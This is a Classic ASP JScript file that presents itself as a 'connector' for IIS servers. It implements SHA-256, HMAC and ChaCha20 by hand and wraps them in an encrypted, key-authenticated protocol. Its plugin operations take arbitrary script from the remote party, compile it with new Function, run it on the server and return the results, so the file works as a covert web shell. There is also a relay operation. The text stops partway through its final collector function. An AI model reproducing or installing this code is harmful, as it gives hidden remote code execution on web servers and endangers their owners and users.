<%@ Language="JScript" %><%
// NoOne Single-File Classic ASP Connector (NNEP/1.0 + P0 Dynamic Plugin Engine).
// Strict ECMAScript 3 (IIS JScript 5.x compatible), zero external COM crypto dependencies.
// Stateless PSK Encrypt-then-MAC (ChaCha20 + HMAC-SHA256) with minimal binary KV payload.

var NNEP_HEADER_SIZE = 15;
var NNEP_TAG_SIZE = 16;
var NNEP_MIN_FRAME = 31;
var NNEP_VER = 1;
var NNEP_FLAG_RESP = 1;

var NNEP_MAX_PAYLOAD = 262144;
var NNEP_MAX_CACHED = 16;
var NNEP_MAX_CACHE_BYTES = 2097152;
var NNEP_MAX_RESULT = 4194304;
var NNEP_MAX_ERR_DETAIL = 512;

var NNEP_SHA256_K = [
    0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1, 0x923f82a4, 0xab1c5ed5,
    0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3, 0x72be5d74, 0x80deb1fe, 0x9bdc06a7, 0xc19bf174,
    0xe49b69c1, 0xefbe4786, 0x0fc19dc6, 0x240ca1cc, 0x2de92c6f, 0x4a7484aa, 0x5cb0a9dc, 0x76f988da,
    0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7, 0xc6e00bf3, 0xd5a79147, 0x06ca6351, 0x14292967,
    0x27b70a85, 0x2e1b2138, 0x4d2c6dfc, 0x53380d13, 0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85,
    0xa2bfe8a1, 0xa81a664b, 0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070,
    0x19a4c116, 0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a, 0x5b9cca4f, 0x682e6ff3,
    0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208, 0x90befffa, 0xa4506ceb, 0xbef9a3f7, 0xc67178f2
];

function nnepStrToBytes(s) {
    var out = [], i;
    for (i = 0; i < s.length; i++) {
        var c = s.charCodeAt(i);
        if (c < 0x80) {
            out.push(c);
        } else if (c < 0x800) {
            out.push(0xc0 | (c >> 6), 0x80 | (c & 0x3f));
        } else {
            out.push(0xe0 | (c >> 12), 0x80 | ((c >> 6) & 0x3f), 0x80 | (c & 0x3f));
        }
    }
    return out;
}

function nnepBytesToStr(b, off, len) {
    var s = "", i = off, end = off + len;
    while (i < end) {
        var c = b[i++] & 0xff;
        if (c < 0x80) {
            s += String.fromCharCode(c);
        } else if ((c & 0xe0) === 0xc0 && i < end) {
            var c2 = b[i++] & 0xff;
            s += String.fromCharCode(((c & 0x1f) << 6) | (c2 & 0x3f));
        } else if ((c & 0xf0) === 0xe0 && i + 1 < end) {
            var c2b = b[i++] & 0xff;
            var c3b = b[i++] & 0xff;
            s += String.fromCharCode(((c & 0x0f) << 12) | ((c2b & 0x3f) << 6) | (c3b & 0x3f));
        } else {
            s += String.fromCharCode(c);
        }
    }
    return s;
}

function nnepRawStrToBytes(s) {
    var out = [], i;
    for (i = 0; i < s.length; i++) out[i] = s.charCodeAt(i) & 0xff;
    return out;
}

function nnepBytesToRawStr(b, off, len) {
    var s = "", i;
    for (i = 0; i < len; i++) s += String.fromCharCode(b[off + i] & 0xff);
    return s;
}

function nnepHexToBytes(h) {
    var out = [], i;
    for (i = 0; i < h.length; i += 2) {
        out[i >> 1] = parseInt(h.substr(i, 2), 16) & 0xff;
    }
    return out;
}

function nnepBytesToHex(b) {
    var hex = "0123456789abcdef", out = "", i;
    for (i = 0; i < b.length; i++) {
        var v = b[i] & 0xff;
        out += hex.charAt((v >>> 4) & 0x0f) + hex.charAt(v & 0x0f);
    }
    return out;
}

function nnepBytesToBase64(b, urlSafe) {
    var alpha = urlSafe
        ? "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_"
        : "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    var out = "", i, n = b.length, b0, b1, b2;
    for (i = 0; i < n; i += 3) {
        b0 = b[i] & 0xff;
        b1 = (i + 1 < n) ? (b[i + 1] & 0xff) : 0;
        b2 = (i + 2 < n) ? (b[i + 2] & 0xff) : 0;
        out += alpha.charAt(b0 >>> 2);
        out += alpha.charAt(((b0 & 3) << 4) | (b1 >>> 4));
        if (i + 1 < n) {
            out += alpha.charAt(((b1 & 15) << 2) | (b2 >>> 6));
        } else if (!urlSafe) {
            out += "=";
        }
        if (i + 2 < n) {
            out += alpha.charAt(b2 & 63);
        } else if (!urlSafe) {
            out += "=";
        }
    }
    return out;
}

function nnepBase64ToBytes(s, urlSafe) {
    if (typeof s !== "string") return null;
    s = s.replace(/^\s+|\s+$/g, "");
    if (s.length === 0) return null;
    if (urlSafe) {
        if (s.indexOf("+") >= 0 || s.indexOf("/") >= 0) return null;
        s = s.replace(/-/g, "+").replace(/_/g, "/").replace(/=+$/, "");
        var rem = s.length % 4;
        if (rem === 1) return null;
        if (rem === 2) s += "==";
        else if (rem === 3) s += "=";
    } else {
        if ((s.length % 4) !== 0) return null;
    }
    if (!/^[A-Za-z0-9+/]+={0,2}$/.test(s)) return null;
    var alpha = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    var out = [], i, c0, c1, c2, c3, n = s.length;
    for (i = 0; i < n; i += 4) {
        c0 = alpha.indexOf(s.charAt(i));
        c1 = alpha.indexOf(s.charAt(i + 1));
        c2 = s.charAt(i + 2) === "=" ? -1 : alpha.indexOf(s.charAt(i + 2));
        c3 = s.charAt(i + 3) === "=" ? -1 : alpha.indexOf(s.charAt(i + 3));
        if (c0 < 0 || c1 < 0 || (s.charAt(i + 2) !== "=" && c2 < 0) || (s.charAt(i + 3) !== "=" && c3 < 0)) return null;
        out.push(((c0 << 2) | (c1 >>> 4)) & 0xff);
        if (c2 >= 0) out.push((((c1 & 15) << 4) | (c2 >>> 2)) & 0xff);
        if (c3 >= 0) out.push((((c2 & 3) << 6) | c3) & 0xff);
    }
    return out;
}

function nnepConcat(a, b) {
    var out = [], i;
    for (i = 0; i < a.length; i++) out[i] = a[i];
    for (i = 0; i < b.length; i++) out[a.length + i] = b[i];
    return out;
}

function nnepSlice(a, off, len) {
    var out = [], i;
    for (i = 0; i < len; i++) out[i] = a[off + i];
    return out;
}

function nnepConstEq(a, b) {
    if (!a || !b || a.length !== b.length) return false;
    var diff = 0, i;
    for (i = 0; i < a.length; i++) diff |= (a[i] ^ b[i]) & 0xff;
    return diff === 0;
}

function nnepReadBE32(b, off) {
    return (((b[off] & 0xff) << 24) | ((b[off + 1] & 0xff) << 16) |
        ((b[off + 2] & 0xff) << 8) | (b[off + 3] & 0xff)) >>> 0;
}

function nnepWriteBE32(b, off, v) {
    b[off] = (v >>> 24) & 0xff;
    b[off + 1] = (v >>> 16) & 0xff;
    b[off + 2] = (v >>> 8) & 0xff;
    b[off + 3] = v & 0xff;
}

function nnepReadLE32(b, off) {
    return ((b[off] & 0xff) | ((b[off + 1] & 0xff) << 8) |
        ((b[off + 2] & 0xff) << 16) | ((b[off + 3] & 0xff) << 24)) | 0;
}

function nnepWriteLE32(b, off, v) {
    b[off] = v & 0xff;
    b[off + 1] = (v >>> 8) & 0xff;
    b[off + 2] = (v >>> 16) & 0xff;
    b[off + 3] = (v >>> 24) & 0xff;
}

function nnepRotr(x, n) { return (x >>> n) | (x << (32 - n)); }
function nnepRotl(x, n) { return (x << n) | (x >>> (32 - n)); }

function nnepSha256(msg) {
    var len = msg.length;
    var padLen = Math.floor((len + 9 + 63) / 64) * 64;
    var padded = [], i, off;
    for (i = 0; i < padLen; i++) padded[i] = 0;
    for (i = 0; i < len; i++) padded[i] = msg[i] & 0xff;
    padded[len] = 0x80;
    var bitHi = Math.floor(len / 0x20000000);
    var bitLo = (len * 8) >>> 0;
    nnepWriteBE32(padded, padLen - 8, bitHi);
    nnepWriteBE32(padded, padLen - 4, bitLo);

    var h0 = 0x6a09e667 | 0, h1 = 0xbb67ae85 | 0, h2 = 0x3c6ef372 | 0, h3 = 0xa54ff53a | 0;
    var h4 = 0x510e527f | 0, h5 = 0x9b05688c | 0, h6 = 0x1f83d9ab | 0, h7 = 0x5be0cd19 | 0;
    var w = [];

    for (off = 0; off < padLen; off += 64) {
        for (i = 0; i < 16; i++) w[i] = nnepReadBE32(padded, off + i * 4) | 0;
        for (i = 16; i < 64; i++) {
            var s0 = nnepRotr(w[i - 15], 7) ^ nnepRotr(w[i - 15], 18) ^ (w[i - 15] >>> 3);
            var s1 = nnepRotr(w[i - 2], 17) ^ nnepRotr(w[i - 2], 19) ^ (w[i - 2] >>> 10);
            w[i] = (w[i - 16] + s0 + w[i - 7] + s1) | 0;
        }
        var a = h0, b = h1, c = h2, d = h3, e = h4, f = h5, g = h6, h = h7;
        for (i = 0; i < 64; i++) {
            var S1 = nnepRotr(e, 6) ^ nnepRotr(e, 11) ^ nnepRotr(e, 25);
            var ch = (e & f) ^ ((~e) & g);
            var t1 = (h + S1 + ch + NNEP_SHA256_K[i] + w[i]) | 0;
            var S0 = nnepRotr(a, 2) ^ nnepRotr(a, 13) ^ nnepRotr(a, 22);
            var maj = (a & b) ^ (a & c) ^ (b & c);
            var t2 = (S0 + maj) | 0;
            h = g; g = f; f = e; e = (d + t1) | 0;
            d = c; c = b; b = a; a = (t1 + t2) | 0;
        }
        h0 = (h0 + a) | 0; h1 = (h1 + b) | 0; h2 = (h2 + c) | 0; h3 = (h3 + d) | 0;
        h4 = (h4 + e) | 0; h5 = (h5 + f) | 0; h6 = (h6 + g) | 0; h7 = (h7 + h) | 0;
    }
    var out = [];
    nnepWriteBE32(out, 0, h0); nnepWriteBE32(out, 4, h1);
    nnepWriteBE32(out, 8, h2); nnepWriteBE32(out, 12, h3);
    nnepWriteBE32(out, 16, h4); nnepWriteBE32(out, 20, h5);
    nnepWriteBE32(out, 24, h6); nnepWriteBE32(out, 28, h7);
    return out;
}

function nnepHmacSha256(key, data) {
    var k = key.length > 64 ? nnepSha256(key) : key;
    var inner = [], outer = [], i;
    for (i = 0; i < 64; i++) {
        var kb = i < k.length ? (k[i] & 0xff) : 0;
        inner[i] = kb ^ 0x36;
        outer[i] = kb ^ 0x5c;
    }
    for (i = 0; i < data.length; i++) inner[64 + i] = data[i] & 0xff;
    var ih = nnepSha256(inner);
    for (i = 0; i < 32; i++) outer[64 + i] = ih[i];
    return nnepSha256(outer);
}

function nnepQR(w, a, b, c, d) {
    w[a] = (w[a] + w[b]) | 0; w[d] = nnepRotl(w[d] ^ w[a], 16);
    w[c] = (w[c] + w[d]) | 0; w[b] = nnepRotl(w[b] ^ w[c], 12);
    w[a] = (w[a] + w[b]) | 0; w[d] = nnepRotl(w[d] ^ w[a], 8);
    w[c] = (w[c] + w[d]) | 0; w[b] = nnepRotl(w[b] ^ w[c], 7);
}

function nnepChaCha20Xor(key, counter, nonce, src) {
    var s = [
        0x61707865, 0x3320646e, 0x79622d32, 0x6b206574,
        0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0
    ];
    var i, off, r;
    for (i = 0; i < 8; i++) s[4 + i] = nnepReadLE32(key, i * 4);
    s[13] = nnepReadLE32(nonce, 0);
    s[14] = nnepReadLE32(nonce, 4);
    s[15] = nnepReadLE32(nonce, 8);

    var dst = [], w = [], block = [];
    for (off = 0; off < src.length; off += 64) {
        s[12] = counter | 0;
        counter++;
        for (i = 0; i < 16; i++) w[i] = s[i];
        for (r = 0; r < 10; r++) {
            nnepQR(w, 0, 4, 8, 12); nnepQR(w, 1, 5, 9, 13);
            nnepQR(w, 2, 6, 10, 14); nnepQR(w, 3, 7, 11, 15);
            nnepQR(w, 0, 5, 10, 15); nnepQR(w, 1, 6, 11, 12);
            nnepQR(w, 2, 7, 8, 13); nnepQR(w, 3, 4, 9, 14);
        }
        for (i = 0; i < 16; i++) nnepWriteLE32(block, i * 4, (w[i] + s[i]) | 0);
        var n = src.length - off;
        if (n > 64) n = 64;
        for (i = 0; i < n; i++) dst[off + i] = (src[off + i] ^ block[i]) & 0xff;
    }
    return dst;
}

function nnepEncodeKV(entries) {
    var out = [], i, j;
    for (i = 0; i < entries.length; i++) {
        var k = nnepStrToBytes(entries[i][0]);
        var v = entries[i][1];
        out.push((k.length >>> 8) & 0xff, k.length & 0xff);
        for (j = 0; j < k.length; j++) out.push(k[j] & 0xff);
        out.push((v.length >>> 24) & 0xff, (v.length >>> 16) & 0xff, (v.length >>> 8) & 0xff, v.length & 0xff);
        for (j = 0; j < v.length; j++) out.push(v[j] & 0xff);
    }
    return out;
}

function nnepDecodeKV(data) {
    var map = {}, off = 0, len = data.length;
    while (off < len) {
        if (len - off < 2) return null;
        var kLen = ((data[off] & 0xff) << 8) | (data[off + 1] & 0xff);
        off += 2;
        if (len - off < kLen + 4) return null;
        var key = nnepBytesToStr(data, off, kLen);
        off += kLen;
        var vLen = nnepReadBE32(data, off);
        off += 4;
        if (vLen > len - off) return null;
        map["k_" + key] = nnepSlice(data, off, vLen);
        off += vLen;
    }
    return map;
}

function nnepRandomBytes(n) {
    var out = [], i;
    var seed = (new Date()).getTime();
    for (i = 0; i < n; i++) {
        out[i] = (Math.floor(Math.random() * 256) ^ ((seed >>> ((i % 4) * 8)) & 0xff)) & 0xff;
    }
    return out;
}

function nnepRuntimeVersion() {
    if (typeof ScriptEngine === "function" && typeof ScriptEngineMajorVersion === "function") {
        return ScriptEngine() + " " + ScriptEngineMajorVersion() + "." + ScriptEngineMinorVersion();
    }
    return "Classic-ASP-JScript";
}

function nnepIsValidId(s) {
    return typeof s === "string" && /^[A-Za-z0-9._-]{1,64}$/.test(s);
}

function nnepIsValidVer(s) {
    return typeof s === "string" && /^[A-Za-z0-9._+-]{1,32}$/.test(s);
}

function nnepErrMsg(e) {
    if (!e) return "unknown error";
    if (e.message) return "" + e.message;
    if (e.description) return "" + e.description;
    return "" + e;
}

function nnepErrEntries(rt, code, detail) {
    var entries = [
        ["status", nnepStrToBytes("error")],
        ["error", nnepStrToBytes(code)],
        ["runtime", rt]
    ];
    if (detail) {
        var db = nnepStrToBytes("" + detail);
        if (db.length > NNEP_MAX_ERR_DETAIL) db = nnepSlice(db, 0, NNEP_MAX_ERR_DETAIL);
        entries.push(["error_detail", db]);
    }
    return entries;
}

function nnepGetReqStr(req, key) {
    var b = req["k_" + key];
    return b ? nnepBytesToStr(b, 0, b.length) : "";
}

function nnepRemoveFromArr(arr, val) {
    var i;
    for (i = 0; i < arr.length; i++) {
        if (arr[i] === val) {
            arr.splice(i, 1);
            return;
        }
    }
}

function nnepCompilePlugin(srcBytes) {
    var src = nnepBytesToStr(srcBytes, 0, srcBytes.length);
    return new Function("action", "ctx", src);
}

function nnepClosePlugin(fn) {
    if (!fn) return;
    try {
        fn("close", { get: function () { return null; }, getStr: function () { return null; }, put: function () {}, toBytes: nnepStrToBytes, fromBytes: function (b) { return nnepBytesToStr(b, 0, b.length); } });
    } catch (ignored) {
    }
}

function NoOneConnector(pskBytes, forceCacheMode) {
    if (!pskBytes || pskBytes.length !== 32) throw new Error("PSK must be 32 bytes");
    var psk = pskBytes;
    var tagHash = nnepSha256(nnepConcat(nnepStrToBytes("NNEP-TAG"), psk));
    this.magic = [tagHash[0], tagHash[1]];
    this.encKey = nnepHmacSha256(psk, nnepStrToBytes("NNEP-ENC"));
    this.macKey = nnepHmacSha256(psk, nnepStrToBytes("NNEP-MAC"));
    if (forceCacheMode) {
        this.cacheMode = forceCacheMode;
    } else if (typeof Request !== "undefined") {
        this.cacheMode = "ephemeral";
    } else {
        this.cacheMode = "process_mem";
    }
    this.pluginCache = {};
    this.lruOrder = [];
    this.cacheBytes = 0;
}

NoOneConnector.prototype._putCache = function (id, entry) {
    var evicted = [];
    var pk = "p_" + id;
    var old = this.pluginCache[pk];
    if (old) {
        delete this.pluginCache[pk];
        nnepRemoveFromArr(this.lruOrder, id);
        this.cacheBytes -= old.size;
        if (this.cacheBytes < 0) this.cacheBytes = 0;
        nnepClosePlugin(old.fn);
    }
    while (this.lruOrder.length > 0 && (this.lruOrder.length >= NNEP_MAX_CACHED || this.cacheBytes + entry.size > NNEP_MAX_CACHE_BYTES)) {
        var oldestId = this.lruOrder.shift();
        var ev = this.pluginCache["p_" + oldestId];
        if (ev) {
            delete this.pluginCache["p_" + oldestId];
            this.cacheBytes -= ev.size;
            if (this.cacheBytes < 0) this.cacheBytes = 0;
            nnepClosePlugin(ev.fn);
            evicted.push(oldestId);
        }
    }
    this.pluginCache[pk] = entry;
    this.lruOrder.push(id);
    this.cacheBytes += entry.size;
    return evicted;
};

NoOneConnector.prototype._touchLru = function (id) {
    nnepRemoveFromArr(this.lruOrder, id);
    this.lruOrder.push(id);
};

NoOneConnector.prototype._handlePluginLoad = function (req, rt) {
    if (this.cacheMode === "ephemeral") {
        return nnepErrEntries(rt, "cache_unsupported", "ephemeral ASP runtime does not support staging");
    }
    var id = nnepGetReqStr(req, "plugin_id");
    if (!nnepIsValidId(id)) return nnepErrEntries(rt, "invalid_plugin_id", "invalid plugin_id");
    var ver = nnepGetReqStr(req, "plugin_ver");
    if (!nnepIsValidVer(ver)) return nnepErrEntries(rt, "invalid_plugin_ver", "invalid plugin_ver");
    var payload = req["k_payload"];
    if (!payload || payload.length === 0) return nnepErrEntries(rt, "invalid_payload", "missing payload");
    if (payload.length > NNEP_MAX_PAYLOAD) return nnepErrEntries(rt, "payload_too_large", "payload exceeds limit");

    var actualSha = nnepSha256(payload);
    var expectSha = req["k_sha256"];
    if (expectSha) {
        if (expectSha.length !== 32) return nnepErrEntries(rt, "invalid_payload", "sha256 must be 32 bytes");
        if (!nnepConstEq(actualSha, expectSha)) return nnepErrEntries(rt, "digest_mismatch", "payload sha256 mismatch");
    }

    var existing = this.pluginCache["p_" + id];
    if (existing && existing.ver === ver && nnepConstEq(existing.sha256, actualSha)) {
        this._touchLru(id);
        return [
            ["status", nnepStrToBytes("ok")],
            ["runtime", rt],
            ["plugin_id", nnepStrToBytes(id)],
            ["plugin_ver", nnepStrToBytes(ver)],
            ["already_loaded", nnepStrToBytes("1")]
        ];
    }

    var fn;
    try {
        fn = nnepCompilePlugin(payload);
    } catch (e) {
        return nnepErrEntries(rt, "load_failed", nnepErrMsg(e));
    }
    var evicted = this._putCache(id, { id: id, ver: ver, sha256: actualSha, size: payload.length, hits: 0, fn: fn });
    var resp = [
        ["status", nnepStrToBytes("ok")],
        ["runtime", rt],
        ["plugin_id", nnepStrToBytes(id)],
        ["plugin_ver", nnepStrToBytes(ver)],
        ["already_loaded", nnepStrToBytes("0")]
    ];
    if (evicted.length > 0) resp.push(["evicted", nnepStrToBytes(evicted.join(","))]);
    return resp;
};

NoOneConnector.prototype._handlePluginExec = function (req, rt) {
    var id = nnepGetReqStr(req, "plugin_id");
    var ver = nnepGetReqStr(req, "plugin_ver");
    var payload = req["k_payload"];
    var hasPayload = payload && payload.length > 0;
    var wantCache = nnepGetReqStr(req, "cache") === "1";

    var argsMap = {};
    var rawArgs = req["k_args"];
    if (rawArgs && rawArgs.length > 0) {
        argsMap = nnepDecodeKV(rawArgs);
        if (!argsMap) return nnepErrEntries(rt, "invalid_payload", "malformed args KV");
    }

    var entry = null, cacheHit = false, ephemeral = false;
    if (hasPayload) {
        if (payload.length > NNEP_MAX_PAYLOAD) return nnepErrEntries(rt, "payload_too_large", "payload exceeds limit");
        if (wantCache) {
            if (this.cacheMode === "ephemeral") return nnepErrEntries(rt, "cache_unsupported", "ephemeral runtime does not support cache=1");
            if (!nnepIsValidId(id)) return nnepErrEntries(rt, "invalid_plugin_id", "plugin_id required when cache=1");
            if (!nnepIsValidVer(ver)) return nnepErrEntries(rt, "invalid_plugin_ver", "plugin_ver required when cache=1");
        } else if (id.length > 0 && !nnepIsValidId(id)) {
            return nnepErrEntries(rt, "invalid_plugin_id", "invalid plugin_id");
        }

        var actualSha = nnepSha256(payload);
        var expectSha = req["k_sha256"];
        if (expectSha) {
            if (expectSha.length !== 32) return nnepErrEntries(rt, "invalid_payload", "sha256 must be 32 bytes");
            if (!nnepConstEq(actualSha, expectSha)) return nnepErrEntries(rt, "digest_mismatch", "payload sha256 mismatch");
        }

        if (wantCache) {
            var existing = this.pluginCache["p_" + id];
            if (existing && existing.ver === ver && nnepConstEq(existing.sha256, actualSha)) {
                this._touchLru(id);
                existing.hits++;
                entry = existing;
                cacheHit = true;
            } else {
                var fn;
                try { fn = nnepCompilePlugin(payload); } catch (e) { return nnepErrEntries(rt, "load_failed", nnepErrMsg(e)); }
                entry = { id: id, ver: ver, sha256: actualSha, size: payload.length, hits: 0, fn: fn };
                this._putCache(id, entry);
            }
        } else {
            var efn;
            try { efn = nnepCompilePlugin(payload); } catch (e2) { return nnepErrEntries(rt, "load_failed", nnepErrMsg(e2)); }
            entry = { id: id, ver: ver, sha256: actualSha, size: payload.length, hits: 0, fn: efn };
            ephemeral = true;
        }
    } else {
        if (!nnepIsValidId(id)) return nnepErrEntries(rt, "invalid_plugin_id", "plugin_id required when payload is absent");
        entry = this.pluginCache["p_" + id];
        if (!entry) return nnepErrEntries(rt, "plugin_not_found", "plugin not cached: " + id);
        if (ver.length > 0 && entry.ver !== ver) return nnepErrEntries(rt, "plugin_version_mismatch", "cached=" + entry.ver + " requested=" + ver);
        this._touchLru(id);
        entry.hits++;
        cacheHit = true;
    }

    var outEntries = [];
    var ctx = {
        get: function (k) { var v = argsMap["k_" + k]; return v ? v : null; },
        getStr: function (k) { var v = argsMap["k_" + k]; return v ? nnepBytesToStr(v, 0, v.length) : null; },
        put: function (k, v) {
            var vb = (typeof v === "string") ? nnepStrToBytes(v) : v;
            outEntries.push([k, vb]);
        },
        toBytes: nnepStrToBytes,
        fromBytes: function (b) { return nnepBytesToStr(b, 0, b.length); }
    };

    var t0 = (new Date()).getTime();
    var ok;
    try {
        ok = entry.fn("exec", ctx);
    } catch (ex) {
        if (ephemeral) nnepClosePlugin(entry.fn);
        return nnepErrEntries(rt, "exec_failed", nnepErrMsg(ex));
    }
    var durMs = (new Date()).getTime() - t0;
    if (ephemeral) nnepClosePlugin(entry.fn);

    if (ok !== true) {
        return nnepErrEntries(rt, "abi_mismatch", "plugin did not return true");
    }

    var encodedResult = nnepEncodeKV(outEntries);
    if (encodedResult.length > NNEP_MAX_RESULT) {
        return nnepErrEntries(rt, "result_too_large", "result exceeds limit");
    }
    var resp = [
        ["status", nnepStrToBytes("ok")],
        ["runtime", rt],
        ["cache_hit", nnepStrToBytes(cacheHit ? "1" : "0")],
        ["duration_ms", nnepStrToBytes("" + durMs)],
        ["result", encodedResult]
    ];
    if (entry.id && entry.id.length > 0) resp.push(["plugin_id", nnepStrToBytes(entry.id)]);
    if (entry.ver && entry.ver.length > 0) resp.push(["plugin_ver", nnepStrToBytes(entry.ver)]);
    return resp;
};

NoOneConnector.prototype._handlePluginList = function (rt) {
    var lines = [], i;
    for (i = this.lruOrder.length - 1; i >= 0; i--) {
        var e = this.pluginCache["p_" + this.lruOrder[i]];
        if (!e) continue;
        lines.push(e.id + "\t" + e.ver + "\t" + e.size + "\t" + e.hits + "\t" + nnepBytesToHex(e.sha256));
    }
    return [
        ["status", nnepStrToBytes("ok")],
        ["runtime", rt],
        ["cache_mode", nnepStrToBytes(this.cacheMode)],
        ["cache_count", nnepStrToBytes("" + lines.length)],
        ["cache_cap", nnepStrToBytes("" + NNEP_MAX_CACHED)],
        ["cache_bytes", nnepStrToBytes("" + this.cacheBytes)],
        ["cache_max_bytes", nnepStrToBytes("" + NNEP_MAX_CACHE_BYTES)],
        ["max_payload_bytes", nnepStrToBytes("" + NNEP_MAX_PAYLOAD)],
        ["plugins", nnepStrToBytes(lines.join("\n"))]
    ];
};

NoOneConnector.prototype._handlePluginUnload = function (req, rt) {
    var id = nnepGetReqStr(req, "plugin_id");
    if (id !== "*" && !nnepIsValidId(id)) {
        return nnepErrEntries(rt, "invalid_plugin_id", "plugin_id must be valid id or *");
    }
    var unloaded = 0, i;
    if (id === "*") {
        unloaded = this.lruOrder.length;
        for (i = 0; i < this.lruOrder.length; i++) {
            var e = this.pluginCache["p_" + this.lruOrder[i]];
            if (e) nnepClosePlugin(e.fn);
        }
        this.pluginCache = {};
        this.lruOrder = [];
        this.cacheBytes = 0;
    } else {
        var target = this.pluginCache["p_" + id];
        if (target) {
            delete this.pluginCache["p_" + id];
            nnepRemoveFromArr(this.lruOrder, id);
            this.cacheBytes -= target.size;
            if (this.cacheBytes < 0) this.cacheBytes = 0;
            nnepClosePlugin(target.fn);
            unloaded = 1;
        }
    }
    return [
        ["status", nnepStrToBytes("ok")],
        ["runtime", rt],
        ["unloaded", nnepStrToBytes("" + unloaded)]
    ];
};

NoOneConnector.prototype.handleInboundFrame = function (wire, nowUnixSec) {
    if (!wire || wire.length < NNEP_MIN_FRAME) return null;
    if ((wire[0] & 0xff) !== this.magic[0] || (wire[1] & 0xff) !== this.magic[1]) return null;
    var ver = (wire[2] >>> 4) & 0x0f;
    var flags = wire[2] & 0x0f;
    if (ver !== NNEP_VER || (flags & NNEP_FLAG_RESP) !== 0) return null;

    var reqTs = nnepReadBE32(wire, 3);
    if (nowUnixSec > 0 && Math.abs(nowUnixSec - reqTs) > 300) return null;

    var ctEnd = wire.length - NNEP_TAG_SIZE;
    var wantTag = nnepHmacSha256(this.macKey, nnepSlice(wire, 0, ctEnd));
    var diff = 0, i;
    for (i = 0; i < NNEP_TAG_SIZE; i++) {
        diff |= (wire[ctEnd + i] ^ wantTag[i]) & 0xff;
    }
    if (diff !== 0) return null;

    var reqNonce = nnepSlice(wire, 3, 12);
    var plain = nnepChaCha20Xor(this.encKey, 1, reqNonce, nnepSlice(wire, NNEP_HEADER_SIZE, ctEnd - NNEP_HEADER_SIZE));
    var req = nnepDecodeKV(plain);
    if (!req) return null;

    var op = nnepGetReqStr(req, "op");
    var rt = nnepStrToBytes(nnepRuntimeVersion());
    var respEntries;
    if (op === "ping") {
        respEntries = [
            ["status", nnepStrToBytes("ok")],
            ["pong", nnepStrToBytes("1")],
            ["runtime", rt]
        ];
    } else if (op === "echo") {
        respEntries = [
            ["status", nnepStrToBytes("ok")],
            ["runtime", rt]
        ];
        if (req["k_data"]) respEntries.push(["data", req["k_data"]]);
    } else if (this.installedOnly) {
        var n = 0, key;
        for (key in req) if (Object.prototype.hasOwnProperty.call(req, key)) n++;
        if (op !== "plugin_exec" || nnepGetReqStr(req, "plugin_id") !== "diag.sys_info" || nnepGetReqStr(req, "plugin_ver") !== "1.0.0"
                || n !== (req.k_args ? 4 : 3)) {
            respEntries = nnepErrEntries(rt, "operation_denied", null);
        } else {
            var args = req.k_args ? nnepDecodeKV(req.k_args) : {};
            if (!args) respEntries = nnepErrEntries(rt, "invalid_payload", null);
            else {
                var out = [], start = new Date().getTime();
                try {
                    var ctx = { getStr: function(k) { return nnepGetReqStr(args, k) || null; },
                        put: function(k, v) { out.push([k, typeof v === "string" ? nnepStrToBytes(v) : v]); }, toBytes: nnepStrToBytes };
                    if (!nnepInstalledCollector("exec", ctx)) throw new Error("collector failed");
                    var result = nnepEncodeKV(out);
                    respEntries = result.length > NNEP_MAX_RESULT ? nnepErrEntries(rt, "result_too_large", null) : [
                        ["status", nnepStrToBytes("ok")], ["runtime", rt], ["plugin_id", req.k_plugin_id], ["plugin_ver", req.k_plugin_ver],
                        ["cache_hit", nnepStrToBytes("0")], ["duration_ms", nnepStrToBytes(String(new Date().getTime() - start))], ["result", result]];
                } catch (e) { respEntries = nnepErrEntries(rt, "exec_failed", null); }
            }
        }
    } else if (op === "relay") {
        var fwdLen = req["k_frame"] ? req["k_frame"].length : 0;
        respEntries = [
            ["status", nnepStrToBytes("ok")],
            ["forwarded_bytes", nnepStrToBytes("" + fwdLen)]
        ];
    } else if (op === "plugin_load") {
        respEntries = this._handlePluginLoad(req, rt);
    } else if (op === "plugin_exec") {
        respEntries = this._handlePluginExec(req, rt);
    } else if (op === "plugin_list") {
        respEntries = this._handlePluginList(rt);
    } else if (op === "plugin_unload") {
        respEntries = this._handlePluginUnload(req, rt);
    } else {
        respEntries = nnepErrEntries(rt, "unknown_op", null);
    }

    var respPlain = nnepEncodeKV(respEntries);
    var respTs = (nowUnixSec > 0 ? nowUnixSec : reqTs) >>> 0;
    var respNonce = nnepRandomBytes(12);
    nnepWriteBE32(respNonce, 0, respTs);

    var respHdr = [this.magic[0], this.magic[1], (NNEP_VER << 4) | NNEP_FLAG_RESP];
    for (i = 0; i < 12; i++) respHdr[3 + i] = respNonce[i];
    var respCt = nnepChaCha20Xor(this.encKey, 1, respNonce, respPlain);
    var respBody = nnepConcat(respHdr, respCt);
    var respTag = nnepHmacSha256(this.macKey, respBody);
    return nnepConcat(respBody, nnepSlice(respTag, 0, NNEP_TAG_SIZE));
};

// Classic ASP IIS HTTP entry point (IIFE-isolated so connector keys never leak into global scope)
function nnepAspBinToBytes(bin) {
    if (bin && typeof bin.length === "number") return bin;
    var st = Server.CreateObject("ADODB.Stream");
    st.Type = 1; st.Open(); st.Write(bin); st.Position = 0;
    st.Type = 2; st.Charset = "iso-8859-1";
    var s = st.ReadText(); st.Close();
    return nnepRawStrToBytes(s);
}

function nnepAspBytesToBin(arr) {
    if (typeof Server === "undefined" || !Server.CreateObject) return arr;
    var st = Server.CreateObject("ADODB.Stream");
    st.Type = 2; st.Charset = "iso-8859-1"; st.Open();
    st.WriteText(nnepBytesToRawStr(arr, 0, arr.length));
    st.Position = 0; st.Type = 1;
    var bin = st.Read(); st.Close();
    return bin;
}

// BEGIN INSTALLED COLLECTOR
function nnepInstalledCollector(action, ctx) {
